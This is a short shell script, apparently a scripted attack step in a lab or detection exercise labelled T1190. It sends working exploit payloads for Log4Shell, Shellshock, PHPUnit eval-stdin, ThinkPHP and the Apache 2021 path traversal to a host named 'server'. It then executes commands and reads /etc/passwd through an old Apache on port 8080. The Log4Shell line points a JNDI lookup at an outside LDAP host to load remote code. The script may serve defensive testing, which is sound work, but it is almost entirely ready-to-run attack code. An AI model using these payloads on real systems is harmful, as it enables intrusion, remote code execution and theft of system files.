# Attack 6: Attack on known weaknesses (T1190)
# Tries five weaknesses that attackers really use, each with its CVE number. The website has none of
# them. But somebody forgot an old Apache from 2021 on port 8080, and there, one of them works.
set -x
try="curl -s -g -o /dev/null -w %{http_code}\n --max-time 5 --path-as-is"
$try http://server/ -H 'X-Api-Version: ${jndi:ldap://10.20.0.30:1389/a}'                          # CVE-2021-44228, Log4Shell
$try http://server/cgi-bin/status -A '() { :; }; /bin/cat /etc/passwd'                            # CVE-2014-6271, Shellshock
$try http://server/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php -d '<?php echo md5(1);'     # CVE-2017-9841, PHPUnit
$try 'http://server/?s=/index/\think\app/invokefunction&function=system&vars[0]=id'               # CVE-2018-20062, ThinkPHP
$try 'http://server/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'echo; id'                             # CVE-2021-41773, Apache
sleep 2
curl -s --path-as-is 'http://server:8080/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'echo; id; uname -a; head -3 /etc/passwd'
